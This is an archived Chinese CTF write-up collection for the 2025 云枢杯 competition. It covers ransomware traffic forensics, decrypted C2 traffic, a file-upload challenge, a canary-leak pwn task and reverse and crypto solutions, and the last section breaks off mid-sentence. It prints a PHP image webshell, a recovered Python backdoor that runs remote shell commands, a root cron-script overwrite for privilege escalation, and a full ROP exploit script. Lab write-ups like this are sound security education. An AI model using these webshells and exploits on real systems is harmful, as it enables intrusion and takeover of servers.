---
title: 云枢杯 2025 WriteUp 合集
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/04/22/yun-shu-bei-2025-writeup-he-ji
published_at: '2026-04-22'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: '勒索流量 从追踪http流可知，上传了webshell: 然后这边一直在追踪流，…'
license: 版权归原作者所有
content_hash: sha256:4a80dab4ebecb4a8cbc25570b828a99b409453568afc86b5ca5531ba5bb65845
---

> **原文标题**：云枢杯 2025 WriteUp 合集
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/04/22/yun-shu-bei-2025-writeup-he-ji>
> **发布日期**：2026-04-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年4月22日2026年4月22日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

## 勒索流量

从追踪http流可知，上传了webshell:

![image-20260418112015853](./images/02.webp)

然后这边一直在追踪流，但是流太多了，于是拿工具分析了一下：

![image-20260418112312132](./images/03.webp)

看到flag.txt

先看明文 HTTP，确定攻击链

自动化分析结果里已经给了很多非常关键的信息：

- 目标站点在 `C:\Software\Phpstudy_pro\WWW\ctf`
- 攻击者多次访问 `/ctf/upload.php`、`/ctf/upload/index.php`
- 根目录里有 `flag.txt`
- `upload` 目录里有 `s3creT.txt`、`server.py`、`勒索信.docx`
- 后面攻击者还执行了 `certutil -f -encode ... key`，并且又执行了 `type key`

这一步已经能说明：攻击不是“只留下勒索信就走”，而是**先拿 WebShell，再在服务器里横向操作和回显命令结果**。

上传点被打穿，攻击者拿到了代码执行

从 HTTP 流量里能看到一串很明显的探测和利用动作：

- 先访问 `/ctf/upload.php`
- 再尝试访问或上传：
- `1.Phtml`
- `1.PHP`
- `1.PHP3`
- `.user.ini`
- `1.png`

后面攻击者开始频繁对 `/ctf/upload/index.php` 发 POST，请求体里直接是：

```
1=system("dir");
1=system("tasklist");
1=system("type key");
...
```

这说明此时 `upload/index.php` 已经可以执行攻击者传入的 PHP 代码了。

更关键的是，服务器报错里出现了：

```
Parse error ... in C:\Software\Phpstudy_pro\WWW\ctf\upload\1.png(1) : eval()'d code
```

这句非常重要。它说明：

- 被真正执行的不是普通 `.php` 文件
- 而是 `1.png` 这个文件里的内容被 `eval()` 了
- 同时目录里又存在 `.user.ini`

所以这里基本可以判断：**攻击者是通过 `.user.ini` 配合图片马 `1.png` 实现执行的**。常见思路就是借 `.user.ini` 改 `auto_prepend_file` / `auto_append_file`，让 PHP 在访问目录下脚本时自动包含这张“图片”。

再看攻击者执行的目录命令：

```
dir C:\Software\Phpstudy_pro\WWW\ctf
```

回显中直接能看到：

```
2024/01/18  15:06                42 flag.txt
2024/01/18  15:22    <DIR>          upload
2023/11/02  11:36             2,357 upload.php
```

说明 `flag.txt` 确实就在根目录。

攻击者在 upload 目录里放了额外文件

继续看 `dir` 回显，`upload` 目录里有这些关键文件：

```
.user.ini
1.PHP
1.PHP3
1.Phtml
1.png
index.php
s3creT.txt
server.py
勒索信.docx
```

后面又多了一个 `key` 文件。

这里最重要的三个东西是：

- `s3creT.txt`
- `server.py`
- `勒索信.docx`

很多人看到 `key` 会以为那就是“加密密钥”，但后面会发现它其实是个障眼法。

`key` 不是解密密钥，它只是被转码后的勒索信

攻击者后面执行了一条命令：

```
certutil -f -encode C:\Software\Phpstudy_pro\WWW\ctf\upload\勒索信.docx key
```

回显明确显示：

```
输入长度 = 10550
输出长度 = 14564
CertUtil: -encode 命令成功完成。
```

这说明 `key` 只是把 `勒索信.docx` 做了 Base64/PEM 形式的转码输出，不是真正用于通信解密的 key。

后面再执行：

```
type key
```

返回内容也确实是：

```
-----BEGIN CERTIFICATE-----
UEsDB...
...
```

看到开头是 `UEsDB`，其实就是 ZIP / Office 文档的 Base64 特征，说明它本质上还是那个 docx。
所以如果在这里死磕 `key`，就会被题目带偏。

真正的突破口在 `s3creT.txt` 和 `server.py`

这题最关键的地方，是我把 pcap 里的 HTTP POST 正文完整还原后，发现攻击者上传文件时，请求参数里直接带着文件内容。

### `s3creT.txt` 的内容

上传 `s3creT.txt` 的那个请求里，有一个参数：

```
vfaa3464cefd4b=52406E73306D776172335F5631727535
```

这是十六进制，解出来就是：

```
R@ns0mwar3_V1ru5
```

也就是说：

```
s3creT.txt = R@ns0mwar3_V1ru5
```

这一步非常关键，因为它就是后面通信加密所依赖的初始口令。

### `server.py` 的内容

上传 `server.py` 的请求里，另一个参数 `vfaa3464cefd4b` 是一大段十六进制。把它完整转回文本，就能还原出攻击者上传到服务器上的 Python 后门脚本。

核心代码如下：

```
import socket
from Crypto.Cipher import ARC4
import base64
import os
import json
import hashlib

def calculate_md5(string):
    md5_hash = hashlib.md5()
    md5_hash.update(string.encode('utf-8'))
    return md5_hash.hexdigest()

with open("./s3creT.txt", "r") as f:
    key = f.read()
key = calculate_md5(key)

def rc4_encrypt(data, key1):
    ...

def rc4_decrypt(data, key1):
    ...

def t1(data):
    from datetime import datetime
    current_time = datetime.now()
    target_time = current_time.replace(second=0, microsecond=0)
    timestamp = int(target_time.timestamp())
    key1 = hex(timestamp)[2:].zfill(8)
    key1 = re.findall(r'.{2}', key1)
    key1 = [int(i, 16) for i in key1]
    data = list(data)
    for i in range(len(data)):
        data[i] = chr(ord(data[i]) ^ key1[i % 4])
    data = ''.join(data)
    return data
```

后面主逻辑是：

- 监听端口
- 接收对方发来的密文
- 先过 `t1()` 做异或
- 再用 `RC4(MD5(secret))` 解密
- 解出 JSON
- 如果 `opcode == "shell"`，就执行 `os.popen(cmd).read()`
- 再把结果重新加密发回去

这说明 8899/9999 端口的那段“乱码流量”其实根本不是随机噪声，而是攻击者的**自定义加密远控协议**。

整理出加密流程

根据 `server.py`，加密/解密流程可以总结为：

### 明文 → 密文

1. 明文字符串
2. RC4 加密，密钥为 `MD5(R@ns0mwar3_V1ru5)`
3. 结果 Base64
4. 再对 Base64 字符串逐字做 4 字节循环异或
   异或 key 来源于：**当前分钟时间戳** 的十六进制拆分

### 密文 → 明文

1. 先按当前分钟时间戳做逆异或
2. Base64 解码
3. RC4 解密
4. 得到 GBK 文本 / JSON

这里有个小坑：

`t1()` 不是用完整秒级时间戳，而是：

```
current_time.replace(second=0, microsecond=0)
```

也就是**按分钟取整**。
所以解流量时，只要取该数据包所在分钟对应的 Unix 时间戳即可。

解密 8899 / 9999 端口流量

我把 pcap 里 8899 和 9999 的 TCP payload 按流重组，然后按上面的算法逐条解密。

### 8899 端口解密结果

先看到：

```
{"opcode": "shell", "msg": "dir"}
{"opcode": "shell", "msg": "ifconfig"}
{"opcode": "shell", "msg": "type flag.txt"}
```

返回里：

- `dir` 能正常列目录
- `ifconfig` 返回 `NoneResult`
- `type flag.txt` 也返回 `NoneResult`

这很合理，因为此时工作目录在 `upload` 下，直接 `type flag.txt` 找不到。

---

### 9999 端口解密结果

9999 端口这条会话更关键，解出来的命令依次是：

```
{"opcode": "shell", "msg": "dir"}
{"opcode": "shell", "msg": "type flag.txt"}
{"opcode": "shell", "msg": "type C:\\Software\\Phpstudy_pro\\WWW\\ctf\\flag.txt"}
{"opcode": "shell", "msg": "type C:\\Software\\Phpstudy_pro\\WWW\\ctf\\upload.php"}
{"opcode": "shell", "msg": "type C:\\Software\\Phpstudy_pro\\WWW\\ctf\\upload\\index.php"}
```

其中最关键的是第三条，攻击者终于改成了**绝对路径**去读 flag：

```
type C:\Software\Phpstudy_pro\WWW\ctf\flag.txt
```

服务器返回明文：

```
flag{3741b40e-3185-4a9a-80a6-83403e4942fc}
```

所以最终 flag 为：

```
flag{3741b40e-3185-4a9a-80a6-83403e4942fc}
```

复现用解密脚本

思路是：

- 先把 pcap 中某条 TCP payload 提出来
- 按该包所在分钟生成 `t1` 的异或 key
- 再做 RC4 解密

```
import re
import base64
import hashlib
from datetime import datetime

SECRET = "R@ns0mwar3_V1ru5"
KEY = hashlib.md5(SECRET.encode()).hexdigest().encode()

def rc4(data: bytes, key: bytes) -> bytes:
    S = list(range(256))
    j = 0
    out = bytearray()

    # KSA
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]

    # PRGA
    i = j = 0
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        k = S[(S[i] + S[j]) % 256]
        out.append(b ^ k)

    return bytes(out)

def t1_reverse(s: str, packet_ts: int) -> str:
    """
    packet_ts: 该数据包的 unix 时间戳（秒）
    注意：按分钟取整
    """
    ts_min = packet_ts - (packet_ts % 60)
    key_hex = hex(ts_min)[2:].zfill(8)
    arr = [int(x, 16) for x in re.findall(r'.{2}', key_hex)]

    out = []
    for i, ch in enumerate(s):
        out.append(chr(ord(ch) ^ arr[i % 4]))
    return ''.join(out)

def decrypt_payload(raw_bytes: bytes, packet_ts: int) -> str:
    # 网络里发送的是 utf-8 编码后的“异或字符串”
    s = raw_bytes.decode("utf-8")
    s = t1_reverse(s, packet_ts)
    b = base64.b64decode(s)
    plain = rc4(b, KEY)
    return plain.decode("gbk", errors="ignore")

if __name__ == "__main__":
    # 这里替换成你从 pcap 提取出的某条 TCP payload
    raw = b"..."
    packet_ts = 1705562796   # 举例：对应 2024-01-18 07:26 所在分钟
    print(decrypt_payload(raw, packet_ts))
```

```
flag{3741b40e-3185-4a9a-80a6-83403e4942fc}
```

# 钓鱼载荷与 C2 追踪【简单】

![image-20260418155508726](./images/04.webp)

提取，然后解密：

![image-20260418155601727](./images/05.webp)

```bash
G *E@l
ePP x0HTTP/1.1 200 OK
Content-Type: application/x-msdownload

MZ.......Payload_Part1:ZmxhZ3todzIwMjZf

flag{hw2026_
```

![image-20260418155354697](./images/06.webp)

“`bashuid=9981&data=ODlhN19mZDNjXw==
uid=9981&data=ODlhN19mZDNjXw==
data解码：
89a7_fd3c_

````
![image-20260418155947778](https://grrchmy.cn/wp-content/uploads/2026/12/image-20260418155947778.png)

```bash
G *En@l
ePP 4PHTTP/1.1 200 OK
Content-Type: text/plain

cmd=execute&args=NzhiOX0=
````

78b9}

# 逆向签到题【简单】

![image-20260418105336706](./images/07.webp)

将gift字符串解码即可。

![image-20260418105346149](./images/08.webp)

# UPload_is_Funny&Easy

上传图片马：

```bash
GIF89a
<?php @eval($_POST['cmd']); ?>
```

抓包，改后缀php

然后上蚂蚁剑，发现flag在根目录，不可直接读取，几秒后失去shell，多次尝试发现flagggg.sh:

```bash
#!/bin/bash
rm -rf /var/www/html/uploads/*.php
```

shell只要一上，不久就会被删掉。

拿到 shell 之后，先确认当前权限和环境：

```
whoami
uname -a
pwd
```

回显可见当前用户是：

```
www-data
```

说明当前只是普通 Web 权限。

开始最直接的思路肯定是：

```
cat /flag
```

结果返回：

```
cat: /flag: Permission denied
```

这一步其实很关键，它说明了两件事：

1. `/flag` 确实存在
2. 但当前 `www-data` 没有读取权限

后面进一步查看文件属性：

```
ls -l /flag /fllllag.sh
stat /flag /fllllag.sh 2>/dev/null
```

得到关键信息：

```
-r-------- 1 root root 26 Mar  1  2025 /flag
-rwxrwxrwx 1 root root 46 Mar  1  2025 /fllllag.sh
```

也就是说：

- `/flag` 属主是 `root`
- 权限是 `0400`
- 只有 root 能读

单靠当前 webshell，是没法直接读取 flag 的。

---

## 继续信息收集

既然直接读不了 flag，那就得继续找有没有别的突破点。

先检查这个可疑脚本 `/fllllag.sh`，以及它的执行方式：

```
ps -ef | grep -v grep | grep fllllag
grep -R "fllllag.sh" /etc/cron* 2>/dev/null
```

结果发现：

```
/etc/cron.d/flllag-cron:*/2 * * * * /bin/bash /fllllag.sh >> /var/log/fllllag.log 2>&1
```

这一步基本就把整题打穿了。

因为这里说明了：

- `/fllllag.sh` 是 **root 拥有**
- 但权限是 **0777，可写**
- 并且会被 **cron 每 2 分钟以 root 身份执行一次**

这就不是普通的“文件上传”了，而是一个非常典型的：

**可写定时任务脚本 = root 定时命令执行**

漏洞利用思路

此时思路就很明确：

既然我不能直接读 `/flag`，
那就让 **root 帮我读**。

做法就是把 `/fllllag.sh` 改写成：

1. 用 root 权限把 `/flag` 拷贝到网站目录
2. 修改拷贝后文件权限为可读
3. 保留原来的删除功能都无所谓，关键是先把 flag 搬出来

覆盖脚本内容：

```
cat >/fllllag.sh <<'SH'
#!/bin/bash
/bin/cp /flag /var/www/html/flag.txt
/bin/chmod 644 /var/www/html/flag.txt
/bin/rm -rf /var/www/html/uploads/*.php
SH
```

这里执行 `chmod +x /fllllag.sh` 会报错：

```
chmod: changing permissions of '/fllllag.sh': Operation not permitted
```

这是正常的。

原因是：

- 当前用户是 `www-data`
- 文件属主是 `root`
- 虽然因为权限是 `0777`，可以修改**文件内容**
- 但不能修改**文件元数据**，比如 `chmod`

不过这并不影响利用，因为 `/fllllag.sh` 原本就已经是可执行的：

```
-rwxrwxrwx 1 root root ...
```

所以只要内容改成功，cron 下一次执行时就会按新的内容跑。

后面用下面的命令确认脚本内容已经被成功覆盖：

```
cat /fllllag.sh
ls -l /fllllag.sh
```

确认回显为：

```
#!/bin/bash
/bin/cp /flag /var/www/html/flag.txt
/bin/chmod 644 /var/www/html/flag.txt
/bin/rm -rf /var/www/html/uploads/*.php
```

说明利用已经成功布置完成。

等待 cron 执行并读取 flag

因为 cron 配置是：

```
*/2 * * * * /bin/bash /fllllag.sh ...
```

所以最多等两分钟。

可以轮询检查：

```
while true; do
  date
  if [ -f /var/www/html/flag.txt ]; then
    ls -l /var/www/html/flag.txt
    cat /var/www/html/flag.txt
    break
  fi
  sleep 5
done
```

也可以直接访问网页：

```
/flag.txt
```

等到 cron 触发之后，`/flag` 就会被 root 拷贝到 `/var/www/html/flag.txt`，此时即可直接读取。

# Canary！

题目分析

拿到附件后，先看基本信息：

- `ELF 64-bit`
- `not stripped`
- 程序里导入了这些函数：`read`、`puts`、`atoi`、`system`、`__stack_chk_fail`

再看反汇编，`main` 的关键逻辑如下：

```
int main()
{
    setvbuf(stdout, 0, 2, 0);
    srand(time(0) ^ getpid());
    int x = rand();

    read(0, buf, 0x400);

    if (atoi(buf) == x) {
        puts("Okay...");
        system("sh");
    } else {
        puts(buf);
        read(0, buf, 0x400);
        puts(buf);
    }

    // 检查 canary
}
```

题目表面上看像是让我们去猜 `rand()`，但实际上没必要。
因为 `else` 分支里又给了我们一次：

- `puts(buf)`
- `read(0, buf, 0x400)`

这就已经非常危险了。

保护情况

从汇编能看出：

- 有 **stack canary**
- 有 **NX**
- **No PIE**（程序基址固定在 `0x400000`）
- 可以直接用程序内的固定地址做 ROP

`main` 开头这段就是典型 canary：

```
401266: mov    %fs:0x28,%rax
40126f: mov    %rax,-0x18(%rbp)
...
401339: mov    -0x18(%rbp),%rcx
40133d: xor    %fs:0x28,%rcx
401346: je     40134d
401348: call   __stack_chk_fail@plt
```

说明函数返回前会校验栈上的 cookie。

栈布局分析

`main` 的关键栈变量位置：

- `buf` 在 `rbp-0x80`
- canary 在 `rbp-0x18`

所以：

```
buf -> canary 的偏移 = 0x80 - 0x18 = 0x68
```

也就是说，往 `buf` 里输入超过 `0x68` 字节，就会覆盖到 canary。

返回地址偏移再往后算：

```
buf -> saved rip = 0x88
```

这个偏移后面构造 payload 时要用到。

漏洞利用思路

这题的核心不是“爆破 canary”，而是**先泄露 canary，再绕过它**。

利用 `puts(buf)` 泄露 canary

程序第一次 `read(0, buf, 0x400)` 没有限制，直接可以溢出。

这里要注意一个经典细节：

- x64 下的 canary **最低字节通常是 `0x00`**
- 这是专门为了防止字符串函数泄露设计的

但这个题恰好给了我们机会：

我们第一次输入：

```
b'A' * (0x68 + 1)
```

也就是：

- 前 `0x68` 个字节填满 `buf` 到 canary 前面
- 再多写 1 个字节，把 canary 的最低字节 `0x00` 改成 `'A'`

这样一来，后面的 `puts(buf)` 就不会在原来的 canary 首字节处停下，
它会继续往后打印，把 **canary 剩余的 7 个字节**带出来。

于是 canary 就能恢复为：

```
canary = b'\x00' + leaked_7_bytes
```

这就是这题最关键的一步。

第二次 `read(0, buf, 0x400)` 给了我们真正的控制机会。

这次 payload 要做两件事：

1. 把正确的 canary 写回去，绕过校验
2. 覆盖返回地址，劫持执行流

因为程序本身 `No PIE`，地址固定，可以直接 ROP。

ROP 选择

题目本身就导入了 `system`，而且 `.rodata` 里还有字符串 `"sh"`，
所以最简单的思路就是直接：

```
system("sh")
```

我这里用到的地址如下：

```
ret             = 0x40101a
pop rdi ; ret   = 0x4013c3
system@plt      = 0x401100
"sh"            = 0x40200c
```

`0x4013c3` 这个 gadget 不是正常反汇编直接给你的，而是“卡字节”得到的：

`__libc_csu_init` 结尾有：

```
4013c2: 41 5f    pop r15
4013c4: c3       ret
```

如果从 `0x4013c3` 开始解释，就是：

```
5f c3
pop rdi
ret
```

所以可以直接把 `0x4013c3` 当成 `pop rdi ; ret` 来用。

这也是一道很常见的小技巧：
**从一条指令的中间位置取 gadget。**

payload 结构

因为这个函数除了保存 `rbp` 之外，还额外 `push` 了 `rbx`，
所以 canary 后面到返回地址之间不是简单的 16 字节，而是 **24 字节**。

最终第二段 payload：

```
payload =
    b'A' * 0x68
    + canary
    + b'B' * 8      # 对齐/填充
    + b'C' * 8      # saved rbx
    + b'D' * 8      # saved rbp
    + p64(0x40101a) # ret，对齐栈
    + p64(0x4013c3) # pop rdi ; ret
    + p64(0x40200c) # "sh"
    + p64(0x401100) # system@plt
```

这里前面的单独一个 `ret` 主要是为了让栈对齐更稳，避免某些环境下 `system` 调用出问题。

EXP

下面给出一个比较简洁的 exp。
本地和远程都能改着用。

```
#!/usr/bin/env python3
import os
import socket
import struct
import subprocess
import sys
import time
import select

def p64(x):
    return struct.pack('<Q', x)

def recv_some(io, timeout=0.3):
    data = b''
    end = time.time() + timeout

    if isinstance(io, socket.socket):
        fd = io.fileno()
        while time.time() < end:
            r, _, _ = select.select([fd], [], [], max(0.01, end - time.time()))
            if not r:
                break
            chunk = io.recv(4096)
            if not chunk:
                break
            data += chunk
        return data

    fd = io.stdout.fileno()
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], max(0.01, end - time.time()))
        if not r:
            break
        chunk = os.read(fd, 4096)
        if not chunk:
            break
        data += chunk
    return data

def send_all(io, data):
    if isinstance(io, socket.socket):
        io.sendall(data)
    else:
        io.stdin.write(data)
        io.stdin.flush()

OFFSET_CANARY = 0x68
RET           = 0x40101A
POP_RDI_RET   = 0x4013C3
SYSTEM_PLT    = 0x401100
SH_STR        = 0x40200C

def main():
    if len(sys.argv) == 3:
        host = sys.argv[1]
        port = int(sys.argv[2])
        io = socket.create_connection((host, port))
    else:
        io = subprocess.Popen(
            ['./canary'],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            bufsize=0
        )

    # stage 1: leak canary
    stage1 = b'A' * (OFFSET_CANARY + 1)
    send_all(io, stage1)
    time.sleep(0.2)
    out = recv_some(io, 0.5)

    idx = out.find(stage1)
    if idx == -1 or len(out) < idx + len(stage1) + 7:
        print('leak failed')
        print(repr(out))
        return

    canary = b'\x00' + out[idx + len(stage1): idx + len(stage1) + 7]
    print('[+] canary =', canary.hex())

    # stage 2: rop
    payload  = b'A' * OFFSET_CANARY
    payload += canary
    payload += b'B' * 8
    payload += b'C' * 8
    payload += b'D' * 8
    payload += p64(RET)
    payload += p64(POP_RDI_RET)
    payload += p64(SH_STR)
    payload += p64(SYSTEM_PLT)

    send_all(io, payload)
    time.sleep(0.2)

    if isinstance(io, socket.socket):
        io.sendall(b'cat flag\n')
        print(recv_some(io, 0.5).decode(errors='ignore'))
    else:
        io.stdin.write(b'cat flag\n')
        io.stdin.flush()
        print(recv_some(io, 0.5).decode(errors='ignore'))

if __name__ == '__main__':
    main()
```

# double_enc

先看有没有壳

这个程序不能一上来就硬看逻辑，因为它是**带壳的**。

文件特征

查看 PE 节区可以发现只有 3 个节：

- `XPU0`
- `XPU1`
- `.rsrc`

这个命名非常可疑。正常 UPX 是：

- `UPX0`
- `UPX1`

而这里改成了：

- `XPU0`
- `XPU1`

同时文件里还能看到字符串：

```
XPU!
```

这基本就是在提示：**这是个魔改 UPX 壳**。

入口点特征

程序入口点落在壳代码里，反汇编后可以看到非常典型的解压 stub：

- 从 `XPU1` 中取压缩数据
- 解压到 `XPU0`
- 修复跳转/导入
- 最后跳转到真实 OEP

壳代码最后会跳到：

```
0x140001125
```

这就是**真实 OEP**。

脱壳思路

这题最关键的一步不是直接猜算法，而是：

> **先脱壳，再看真实逻辑**

### 可行做法

比赛里可以这样操作：

方法 1：动态脱壳

用 x64dbg 跑起来，跟到壳尾部，看到：

```
jmp 0x140001125
```

在这个跳转处停下，把内存 dump 出来，再修复 IAT。

方法 2：静态观察壳 stub

如果熟悉 UPX stub，也可以直接看出这是一段解压器逻辑，最终 OEP 明确跳到 `0x140001125`，然后直接分析解压后的内存镜像。

我这里走的是**壳 stub + 解压后代码分析**这条路。

进入真实程序后，定位校验函数

跳到 OEP 后，继续往下跟，很快就能看到真正的认证逻辑。关键函数在：

```
0x1400021BF
```

这个函数里有非常明显的几组特征：

提示字符串

程序里有这些字符串：

```
Enter the access token:
Authentication error.
Certification Passed.
```

这说明程序流程很简单：

1. 提示输入 token
2. 做校验
3. 成功/失败输出结果

关键常量

在校验函数里可以直接看到这组 16 字节常量：

```
movabs rax, 0xb50d8427004107b2
movabs rdx, 0x9549dcb9df21d64c
```

拼起来就是：

```
b2 07 41 00 27 84 0d b5 4c d6 21 df b9 dc 49 95
```

这正好是 **16 字节 AES-128 key**。

后面又能看到一段 32 字节的目标密文：

```
2a0f68b0d19e68511fbf27068e8623a46c3195e9fefd03e45cd2d0c46b1edeba
```

再往下还有一段非常明显的 8 字节 key：

```
movabs rdx, 0xc0dec0dec0dec0de
```

以及比较值：

```
movabs rax, 0xa2a7577f072c0e88
cmp rdx, rax
```

这已经非常像：

- 前半段：**AES**
- 后半段：**DES**
- 所以题目名 `double_enc` 就呼应上了

还原程序逻辑

把这段校验函数整理一下，逻辑大概就是：

```
input = read_string();

take first 32 bytes of input -> buf1
AES_encrypt(buf1, key1)
if result != target_32_bytes:
    fail

take bytes 32~39 of input -> buf2
DES_encrypt(buf2, key2)
if result != 0xa2a7577f072c0e88:
    fail

if input[40] != '6':
    fail

if input[41] != '}':
    fail

if strlen(input) != 42:
    fail

success
```

也就是说，flag 的结构其实已经被限定死了：

- 前 32 字节：由 AES 逆出来
- 第 33~40 字节：由 DES 逆出来
- 第 41 字节：固定是 `6`
- 第 42 字节：固定是 `}`

第一段：AES 部分求解

1. AES key

从程序里直接取出：

```
b207410027840db54cd621dfb9dc4995
```

2. 目标密文

程序内置比较值：

```
2a0f68b0d19e68511fbf27068e8623a46c3195e9fefd03e45cd2d0c46b1edeba
```

3. 逆向思路

程序是：

> 把用户输入的前 32 字节加密后，与目标密文比较

所以我们要做的就是：

> **对目标密文做 AES-128-ECB 解密**

解出来得到：

```
flag{fc0f0930-d9c3-eccf-60ec-bc2
```

这正好是前 32 个字符。

DES 部分求解

1. DES key

程序中可见：

```
c0dec0dec0dec0de
```

2. 目标密文

比较值是：

```
a2a7577f072c0e88
```

3. 逆向思路

这里程序是把输入的第 33~40 字节做一轮 DES 运算，再跟目标值比较。

因此直接对目标做 DES-ECB 解密即可，得到：

```
8c6c6dd5
```

最后两个字符

程序继续直接比较：

```
cmp byte ptr [rsp + 0x98], 0x36
cmp byte ptr [rsp + 0x99], 0x7d
```

对应 ASCII：

- `0x36` -> `'6'`
- `0x7d` -> `'}'`

所以最后两位就是：

```
6}
```

拼接最终 flag

把三部分拼起来：

第一部分（AES 解出）

```
flag{fc0f0930-d9c3-eccf-60ec-bc2
```

第二部分（DES 解出）

```
8c6c6dd5
```

第三部分（固定字符）

```
6}
```

最终得到：

```
flag{fc0f0930-d9c3-eccf-60ec-bc28c6c6dd56}
```

十、验证

长度检查：

```
len("flag{fc0f0930-d9c3-eccf-60ec-bc28c6c6dd56}") = 42
```

满足程序最后的：

```
strlen(input) == 42
```

而且：

- 前 32 字节 AES 加密后命中目标
- 中间 8 字节 DES 加密后命中目标
- 最后两字节固定比较也满足

所以这就是正确 flag。

十一、复现脚本

下面给一个最直接的求解脚本。

```
from Crypto.Cipher import AES, DES

# ---------- AES 部分 ----------
aes_key = bytes.fromhex("b207410027840db54cd621dfb9dc4995")
aes_ct  = bytes.fromhex("2a0f68b0d19e68511fbf27068e8623a46c3195e9fefd03e45cd2d0c46b1edeba")

aes_pt = AES.new(aes_key, AES.MODE_ECB).decrypt(aes_ct).decode()

# ---------- DES 部分 ----------
des_key = bytes.fromhex("c0dec0dec0dec0de")
des_ct  = bytes.fromhex("a2a7577f072c0e88")

des_pt = DES.new(des_key, DES.MODE_ECB).decrypt(des_ct).decode()

flag = aes_pt + des_pt + "6}"

print(flag)
```

输出：

```s
flag{fc0f0930-d9c3-eccf-60ec-bc28c6c6dd56}
```

# Gift【简单】

![image-20260418121633250](./images/09.webp)

# 忒修斯的迷宫

题目给出一段 Python 代码与一串十六进制密文，要求恢复被加密的 `flag`。代码定义了一个自实现加密器 `TheseusCipher`：先以 `md5(seed_word)` 作为基础常量，再将**明文前 16 字节**与该常量异或生成初始状态；之后逐字节生成密钥流、异或得到密文，并不断滚动更新状态。题目使用的种子词为 `"Ariadne"`，最终输出的是 `secret` 的加密结果。

题目给出的密文为：

```
d4dae873203956713606e0cf37983c43121d06fa2ef5692378f7b1396023972694a19d3d81b407b71971e7a9c0b1ef53dd
```

该密文直接写在题目源码末尾。

算法分析

先还原题目核心加密逻辑：

```
state[i] = base[i] ^ msg[i]
keystream = (state[0] + state[7]) % 256
c = b ^ keystream
new_knot = (state[3] + c + i) % 256
state = state[1:] + bytes([new_knot])
```

其中：

- `base = md5("Ariadne").digest()`
- 初始状态 `state` 长度为 16 字节
- 每一轮仅使用 `state[0]` 与 `state[7]` 生成密钥流
- 更新时使用 `state[3]`、当前密文和轮次下标 `i`

最关键的一点在于：

> **初始状态不是固定 IV，也不是仅由 key 决定，而是由明文本身参与构造。**

也就是说，前 16 字节明文既是待加密数据，又决定了整个状态机的起始状态。

突破口定位

设：

- 明文为 `p[i]`
- 密文为 `c[i]`
- 初始状态为 `init[i] = base[i] ^ p[i]`

对于前若干轮，由于状态只是左移，尚未完全被新生成的 `new_knot` 覆盖，因此第 `i` 轮时：

- `state[0] = init[i]`
- `state[7] = init[i+7]`

于是前 9 轮满足：

```
c[i] = p[i] ^ ((init[i] + init[i+7]) % 256)
```

代入 `init[i] = base[i] ^ p[i]`，得到：

```
c[i] = p[i] ^ (((base[i] ^ p[i]) + (base[i+7] ^ p[i+7])) % 256)
```

这个关系非常有用。因为在已知 `p[i]` 的情况下，可以枚举得到唯一满足条件的 `p[i+7]`。因此，只要掌握部分前缀明文，就可以把更多位置逐步“带出来”。

利用 flag 格式恢复前 16 字节

CTF 中 flag 一般具有固定前缀：

```
flag{
```

因此可先设定：

- `p[0..4] = b"flag{"`

随后利用前 9 轮关系，依次推出：

- `p[7]`
- `p[8]`
- `p[9]`
- `p[10]`
- `p[11]`

这样，前 16 字节中真正未知的只剩下少数字符。再对剩余位置做可打印字符范围枚举，并将候选前 16 字节代回原始加密过程验证是否能生成题目给出的前 16 字节密文，即可唯一确定完整的前 16 字节。

恢复结果为：

```
flag{th3s3us_&_@
```

这一步完成后，整个初始状态就被完全确定。

顺推解出完整明文

当初始状态确定后，后续解密就非常直接。由于每一轮的状态更新只依赖：

- 当前状态
- 当前密文
- 当前下标 `i`

而题目已经给出了完整密文，所以可以逐轮计算：

```
p[i] = c[i] ^ ((state[0] + state[7]) % 256)
```

再按原逻辑更新状态，即可恢复全部明文，直到解出完整 flag。

参考脚本

```
import hashlib

cipher_hex = "d4dae873203956713606e0cf37983c43121d06fa2ef5692378f7b1396023972694a19d3d81b407b71971e7a9c0b1ef53dd"
ct = bytes.fromhex(cipher_hex)
base = hashlib.md5(b"Ariadne").digest()

def solve_next_char(i, pi):
    for pj in range(256):
        ks = ((base[i] ^ pi) + (base[i + 7] ^ pj)) % 256
        if (pi ^ ks) == ct[i]:
            return pj
    return None

def encrypt_first16(msg16: bytes) -> bytes:
    state = bytearray(16)
    for i in range(16):
        state[i] = base[i] ^ msg16[i]

    out = bytearray()
    for i, b in enumerate(msg16):
        keystream = (state[0] + state[7]) % 256
        c = b ^ keystream
        out.append(c)

        new_knot = (state[3] + c + i) % 256
        state = state[1:] + bytes([new_knot])

    return bytes(out)

candidate16 = None
prefix = b"flag{"

for x5 in range(32, 127):
    for x6 in range(32, 127):
        p = [None] * 16
        for i, ch in enumerate(prefix):
            p[i] = ch
        p[5] = x5
        p[6] = x6

        for i in range(9):
            p[i + 7] = solve_next_char(i, p[i])

        msg16 = bytes(p)
        if encrypt_first16(msg16) == ct[:16]:
            candidate16 = msg16
            break
    if candidate16:
        break

print("[+] first16 =", candidate16)

state = bytearray(16)
for i in range(16):
    state[i] = base[i] ^ candidate16[i]

pt = bytearray(candidate16)

for i in range(len(ct)):
    keystream = (state[0] + state[7]) % 256
    pi = ct[i] ^ keystream

    if i >= 16:
        pt.append(pi)

    new_knot = (state[3] + ct[i] + i) % 256
    state = state[1:] + bytes([new_knot])

print("[+] flag =", pt.decode())
```

---

## 最终结果

```
flag{th3s3us_&_@ri@dn3_t4ngl3d_1n_s3lf_r3f3r3nc3}
```

# 什么是快乐星球

![image-20260418152832993](./images/10.webp)

![image-20260418153900320](./images/11.webp)

先看表面现象

最开始看到图片底部一大片黑块，很容易想到两种常见套路：

1. 图片高度被故意写小了，下面还有内容没显示出来
